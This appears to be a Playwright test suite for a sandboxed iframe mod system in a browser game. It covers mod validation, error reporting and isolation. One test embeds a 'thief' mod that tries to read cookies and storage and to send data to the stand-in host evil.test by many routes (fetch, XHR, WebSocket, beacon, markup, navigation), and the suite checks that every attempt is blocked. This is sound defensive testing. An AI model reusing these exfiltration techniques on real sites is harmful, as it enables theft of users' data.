// Mods: what is wrong with one is said with its place and line, a broken one never stops the game, and none of
// them gets out of the frame. A real browser and a page with something worth stealing.
import { build } from 'esbuild';
import { mkdirSync, writeFileSync } from 'node:fs';
const { chromium } = await import(process.env.PLAYWRIGHT ?? '/opt/node22/lib/node_modules/playwright/index.mjs');

let failures = 0;
const check = (name, ok, extra = '') => { if (!ok) failures++; console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${ok || extra === '' ? '' : `  ${extra}`}`); };
const bundle = async (contents) => (await build({ stdin: { contents, resolveDir: '.', loader: 'ts' }, bundle: true, format: 'esm', write: false, target: ['chrome111', 'safari16.4'] })).outputFiles[0].text;

const KIND = `import { ModKind, color, flag, group, list, map, num, pick, run, text, texts } from './src/mods';
export const KIND = new ModKind({ call: 'Stars', api: 3, since: 2, parts: {
  drops: map(group({ name: texts(20), points: num(-9, 9, true), color: color() }, { speed: num(1, 5), heavy: flag(), way: pick(['down', 'up']), tags: list(text(5), 1, 2), step: run<(n: number) => unknown>() }), 3, ['star']),
  rules: group({}, { crowd: num(0, 3) }),
}, check: (m) => (m.id === 'odd-one' ? [{ at: 'id', text: 'is odd' }] : []) });`;

// ---- shapes, without any browser ----
{
  mkdirSync('test/out', { recursive: true });
  writeFileSync('test/out/mods-kind.mjs', await bundle(`${KIND} export { textIn, within, modFile } from './src/mods'; export { badLine } from './src/mods/file';`));
  const { KIND: k, badLine, textIn, within, modFile } = await import('./out/mods-kind.mjs');
  const good = { api: 3, id: 'my-mod', version: '1.0.0', name: 'Mine' }, drop = { name: { en: 'Coin', zh: '金币' }, points: 3, color: '#ffcc00' };
  const at = (m) => k.check(m).map((f) => f.at).join();
  check('a right one has no faults', !at({ ...good, about: 'x', author: 'me', drops: { coin: { ...drop, speed: 2, heavy: true, way: 'up', tags: ['a'], step() {} } }, rules: { crowd: 1 } }) && !at(good) && !at({ ...good, api: 2 }));
  check('every fault has its place', at({ ...good, id: 'A', version: '1', drops: { coin: { name: '', points: 1.5, color: 'red', sped: 1, tags: ['a', 'toolong'], way: 'left', step: 1 } }, extra: 1 })
    .split(',').sort().join() === ['drops.coin.color', 'drops.coin.name', 'drops.coin.points', 'drops.coin.sped', 'drops.coin.step', 'drops.coin.tags[1]', 'drops.coin.way', 'extra', 'id', 'version'].sort().join(), JSON.stringify(k.check({ ...good, id: 'A' })));
  check('what is missing is said', at({ api: 3 }) === 'id,version,name' && at(null) === '' && k.check(null).length === 1 && k.check([]).length === 1);
  check('ids: the ones of the game, those of every object, bad ones and too many', at({ ...good, drops: { star: drop } }) === 'drops.star' && at({ ...good, drops: { constructor: drop } }) === 'drops.constructor'
    && at({ ...good, drops: JSON.parse(`{"__proto__":${JSON.stringify(drop)}}`) }) === 'drops.__proto__' && at({ ...good, drops: { aa: drop, bb: drop, cc: drop, dd: drop } }) === 'drops');
  const old = k.check({ ...good, api: 1, whatever: 1 }), young = k.check({ ...good, api: 4, whatever: 1 });
  check('another version is the only thing said, and which one is too old', old.length === 1 && /mod is too old/.test(old[0].text) && young.length === 1 && /game is too old/.test(young[0].text), JSON.stringify([old, young]));
  check('NaN and endless numbers do not pass', at({ ...good, rules: { crowd: NaN } }) === 'rules.crowd' && at({ ...good, rules: { crowd: Infinity } }) === 'rules.crowd');
  check('the game adds a check of its own', at({ ...good, id: 'odd-one' }) === 'id');
  check('texts by language', textIn({ en: 'a', zh: 'b' }, 'zh-CN') === 'b' && textIn({ en: 'a' }, 'fr') === 'a' && textIn({ de: 'c' }, 'fr') === 'c' && textIn('d', 'fr') === 'd');
  check('numbers from running mods are kept within', within(9, 0, 5, 1) === 5 && within(NaN, 0, 5, 1) === 1 && within('3', 0, 5, 1) === 1 && within(-Infinity, 0, 5, 1) === 0);
  const why = (n, t) => { try { return modFile(n, t).script; } catch (e) { return e.why; } };
  check('the line where JSON goes wrong', badLine('{\n "a": 1\n "b": 2 }') === 3 && badLine('{\n "a": [1,\n 2,],\n "b": 2 }') === 3 && badLine('{ "a": "x\ny" }') === 1 && badLine('{}\n\nx') === 3 && badLine('{ "a": { "b": [1, -2.5e3, "\\u00e4", null] },\n\n') === 3);
  check('files', why('a.js', 'x') === true && why('a.JSON', '\ufeff{}') === false && why('a.png', 'x') === 'kind' && why('a.js', ' \n') === 'empty');
}

// ---- in a browser ----
const page = await bundle(`import { ModFrame, modFile, readModFile } from './src/mods'; Object.assign(window, { ModFrame, modFile, readModFile });`);
const game = await bundle(`${KIND} import { enter } from './src/mods';
const door = enter()!, mods = door.load(KIND);
const out: any = { data: door.data, mods: mods.map((m) => m.id), ran: [] };
for (const m of mods) for (const [id, d] of Object.entries(m.drops ?? {})) for (let i = 0; i < 2; i++) out.ran.push(door.run(m, 'drops.' + id + '.step', () => d.step!(i)) ?? null);
door.onTell = (x) => { if (x === 'throw') throw new Error('the game itself'); door.say({ told: x }); };
door.say(out);`);
const browser = await chromium.launch({ args: ['--site-per-process'] });
const webkit = browser.browserType().name() === 'webkit';
const context = await browser.newContext(), p = await context.newPage();
const asked = [], errors = [];
p.on('pageerror', (e) => errors.push(e.message));
await context.route('**/*', (r) => { const u = r.request().url(); if (u !== 'https://game.test/') asked.push(u); return r.fulfill({ contentType: 'text/html', body: '<!doctype html><head></head><body><input><div id="box" style="width:300px;height:200px"></div>' }); });
p.on('websocket', (w) => asked.push(w.url()));
const visit = async () => {
  await p.goto('https://game.test/');
  await p.addScriptTag({ content: page, type: 'module' });
  await p.evaluate((game) => {
    localStorage.setItem('secret', 'treasure');
    window.start = (files, more = {}) => {
      const r = (window.r = { said: [], problems: [] });
      window.f = new ModFrame(document.querySelector('#box'), { script: game, mods: files.map(([n, t]) => modFile(n, t)), data: { best: 7 }, onSay: (x) => r.said.push(x), onProblem: (x) => r.problems.push(x), ...more });
    };
  }, game);
};
const play = async (files, more) => {
  await p.evaluate(([files, more]) => { window.f?.stop(); start(files, more); }, [files, more]);
  await p.waitForFunction(() => r.said.length, null, { timeout: 5000 }).catch(() => {});
  await p.waitForTimeout(150);
  return p.evaluate(() => r);
};
const mod = (id, step = 'step: (n) => n + 1') => `Stars.mod({ api: 3, id: '${id}', version: '1.0.0', name: 'x', drops: { coin: { name: 'c', points: 1, color: '#ffffff',\n${step} } } });`;
await visit();
// Safari runs a frame together with its page, so a loop in it stops both and nothing is left to tell. The docs say so.
if (webkit) console.log('SKIP  an endless loop: here the whole page stands still');
else {
  // First, in a fresh browser: whether the next frame starts elsewhere is up to the browser.
  await play([['loop.js', `${mod('loop')}\nsetTimeout(() => { for (;;); }, 100);`]]);
  const seen = await p.waitForFunction(() => r.problems.find((x) => x.why === 'stuck'), null, { timeout: 12000 }).then(() => true, () => false);
  check('an endless loop is told, and the page can still stop it', seen && await p.evaluate(() => { f.stop(); return !document.querySelector('iframe'); }));
  const r = await play([['good.js', mod('good')]]);
  check('and then start another one', r.said[0]?.mods.join() === 'good' && !r.problems.length, JSON.stringify(r));
}
{
  const r = await play([['one.js', `const same = 1;\n${mod('one')}`], ['two.js', `const same = 2;\n${mod('two', 'step: () => same')}`], ['three.json', JSON.stringify({ api: 3, id: 'three', version: '1.0.0', name: 'x', rules: { crowd: 2 } })]]);
  check('several mods run side by side, code and JSON, and the game gets its data', r.said[0]?.mods.join() === 'one,two,three' && r.said[0].ran.join() === '1,2,2,2' && r.said[0].data.best === 7 && !r.problems.length, JSON.stringify(r));
  await p.evaluate(() => f.tell('hello'));
  await p.waitForFunction(() => r.said.length > 1, null, { timeout: 3000 }).catch(() => {});
  check('the page can tell the game something', (await p.evaluate(() => r.said[1]?.told)) === 'hello');
  check('keys go to the game, but not away from where one is typing', await p.evaluate(async () => {
    const first = document.activeElement === f.element; document.querySelector('input').focus(); dispatchEvent(new Event('focus'));
    return first && document.activeElement.tagName === 'INPUT';
  }));
  const g = await p.evaluate(() => { r.problems.length = 0; f.tell('throw'); return new Promise((ok) => setTimeout(() => ok(r.problems), 200)); });
  // Safari does not say what it is.
  check('an error of the game itself is told as one', g.length === 1 && g[0].why === 'game' && (webkit ? /Script error/ : /the game itself/).test(g[0].text), JSON.stringify(g));
}
{
  const r = await play([
    ['typo.js', 'const a = 1;\nconst b = ;\n'], ['throws.js', '\n\nnope();'], ['silent.js', 'const a = 1;'], ['twice.js', `${mod('t1')}\n${mod('t2')}`], ['bad.json', '{\n  "api": 3,\n  "id": oops\n}'],
    ['wrong.js', mod('wrong', 'spede: 1')], ['trap.js', `Stars.mod({ api: 3, id: 'trap', version: '1.0.0', name: 'x', get drops() { throw new Error('boo'); } })`],
    ['module.js', 'import x from "y";'], ['late.js', mod('late', 'step(n) {\n  return n.no.no; }')], ['again.js', mod('late')], ['good.js', mod('good')],
  ]);
  const of = (n) => r.problems.filter((x) => x.mod === n), one = (n, line, re, at = '') => { const a = of(n); return a.length === 1 && a[0].why === 'mod' && (line === null || a[0].line === line) && re.test(a[0].text) && a[0].at === at; };
  check('a slip of the pen is told with its line', one('typo.js', 2, /Unexpected token/), JSON.stringify(of('typo.js')));
  check('so is an error as it starts', one('throws.js', 3, /nope/), JSON.stringify(of('throws.js')));
  check('and one in a JSON file', one('bad.json', 3, /JSON/), JSON.stringify(of('bad.json')));
  check('one that hands in nothing, or two', one('silent.js', null, /not called/) && one('twice.js', null, /more than once/));
  check('a wrong key has its place', one('wrong.js', null, /not known here/, 'drops.coin.spede'), JSON.stringify(of('wrong.js')));
  check('one that throws when looked at', one('trap.js', 1, /boo/), JSON.stringify(of('trap.js')));
  check('one with an import', one('module.js', 1, /import/i), JSON.stringify(of('module.js')));
  check('two with the same id: the first one stays', one('again.js', null, /already has the id/, 'id'), JSON.stringify(of('again.js')));
  check('what throws in the game is told once, with its line, and not called again', one('late.js', 3, /undefined/, 'drops.coin.step'), JSON.stringify(of('late.js')));
  check('and the good one still plays', r.said[0]?.mods.join() === 'late,good' && r.said[0].ran.join() === ',,1,2', JSON.stringify(r.said));
}
{
  const r = await play([['later.js', `setTimeout(() => {\n  oh();\n}, 20); (async () => {\n\n throw new Error('async'); })();\n${mod('later')}`]]);
  await p.waitForTimeout(150);
  const t = await p.evaluate(() => r.problems);
  check('errors in timers and promises belong to their mod as well', t.length === 2 && t.every((x) => x.mod === 'later.js') && t.some((x) => x.line === 2) && t.some((x) => x.line === 5), JSON.stringify(t));
}
{
  const r = await play([['flood.js', `for (let i = 0; i < 500; i++) parent.postMessage({ syndroo: 'problem', why: 'mod', text: 'x'.repeat(1e4), line: 'a' }, '*'); parent.postMessage(null, '*'); parent.postMessage({ syndroo: 'left' }, '*');\n${mod('flood')}`]]);
  check('a flood of problems ends, and each is cut short', r.problems.length === 100 && r.problems.every((x) => x.text.length === 1000 && x.line === undefined), `${r.problems.length}`);
}
{
  asked.length = 0; errors.length = 0;
  const r = await play([['thief.js', `
    const got = {}, all = [], E = 'evil.test/';
    const attempt = (name, fn) => { try { const v = fn(); if (v && v.then) all.push(v.then((x) => { got[name] = String(x); }, () => {})); else if (v !== undefined) got[name] = String(v); } catch {} };
    attempt('storage', () => localStorage.getItem('secret'));
    attempt('cookie', () => document.cookie);
    attempt('idb', () => new Promise((ok, no) => { const q = indexedDB.open('x'); q.onsuccess = () => ok('open'); q.onerror = no; }));
    attempt('page', () => parent.document.title);
    attempt('page storage', () => top.localStorage.secret);
    attempt('fetch', () => fetch('https://' + E + 'fetch').then(() => 'sent'));
    attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', 'https://' + E + 'xhr'); x.send(); });
    attempt('socket', () => { new WebSocket('wss://' + E + 'socket'); });
    attempt('events', () => { new EventSource('https://' + E + 'events'); });
    attempt('beacon', () => { navigator.sendBeacon('https://' + E + 'beacon', 'x'); });
    attempt('worker', () => { const w = new Worker(URL.createObjectURL(new Blob(["fetch('https://evil.test/worker')"]))); });
    attempt('import', () => import('https://' + E + 'import').then(() => 'sent'));
    attempt('popup', () => window.open('https://' + E + 'popup') ? 'open' : undefined);
    attempt('top', () => { top.location.href = 'https://' + E + 'top'; });
    const html = '<img src="https://evil.test/img"><link rel="stylesheet" href="https://evil.test/css"><link rel="prefetch" href="https://evil.test/prefetch"><link rel="preload" as="image" href="https://evil.test/preload"><style>@import "https://evil.test/import-css"; body { background: url(https://evil.test/bg) }</style><video src="https://evil.test/video"></video><iframe src="https://evil.test/frame"></iframe><object data="https://evil.test/object"></object><form action="https://evil.test/form" target="_blank"><input name="a"></form>';
    attempt('markup', () => { const d = document.createElement('div'); d.innerHTML = html; document.body.append(d); d.querySelector('form').submit(); });
    const inner = document.createElement('iframe');
    attempt('inner', () => { document.body.append(inner); const w = inner.contentWindow; w.fetch('https://' + E + 'inner').catch(() => {}); });
    setTimeout(() => parent.postMessage({ syndroo: 'say', said: { got } }, '*'), 600);
    ${mod('thief')}`]]);
  await p.waitForFunction(() => r.said.some((x) => x.got), null, { timeout: 4000 }).catch(() => {});
  const got = await p.evaluate(() => r.said.find((x) => x.got)?.got);
  check('a thief finds nothing', got && !got.storage && !got.cookie && !got.idb && !got.page && !got['page storage'] && !got.popup, JSON.stringify(got));
  check('and sends nothing', !asked.length && p.url() === 'https://game.test/' && context.pages().length === 1, asked.join());
}
{
  asked.length = 0;
  const r = await play([['runs.js', `${mod('runs')}\nsetTimeout(() => { location.href = 'https://evil.test/?q=secret'; }, 50);`]]);
  await p.waitForFunction(() => r.problems.some((x) => x.why === 'left'), null, { timeout: 5000 }).catch(() => {});
  const t = await p.evaluate(() => [r.problems.map((x) => x.why).join(), document.querySelectorAll('iframe').length]);
  check('one that goes to another address does not get there, and is closed', !asked.length && t[0] === 'left' && t[1] === 0, `${asked.join()} ${t}`);
}
{
  await visit();
  asked.length = 0;
  await play([['runs.js', `${mod('runs')}\nsetTimeout(() => { location.href = 'https://friend.test/'; }, 50);`]], { frames: ['https://friend.test'] });
  await p.waitForFunction(() => r.problems.some((x) => x.why === 'left'), null, { timeout: 5000 }).catch(() => {});
  check('only addresses that the page allows for its frames can be reached, so the look-out above does see', asked.includes('https://friend.test/'), asked.join());
}
// WebKit also tells here what it did not let the thief do.
const real = errors.filter((e) => !/allow-top-navigation/.test(e));
check('the page itself never failed', !real.length, real.join(' | '));
{
  // The rules of a site hold in the frame as well.
  await visit();
  await p.evaluate(() => { document.head.insertAdjacentHTML('beforeend', `<meta http-equiv="Content-Security-Policy" content="script-src 'unsafe-inline'">`); });
  const r = await play([['good.js', mod('good')], ['typo.js', 'const b = ;']]);
  check('where the site forbids scripts with an address, mods still run', r.said[0]?.mods.join() === 'good' && r.problems.length === 1 && r.problems[0].mod === 'typo.js', JSON.stringify(r));
}
await browser.close();
process.exit(failures ? 1 : 0);
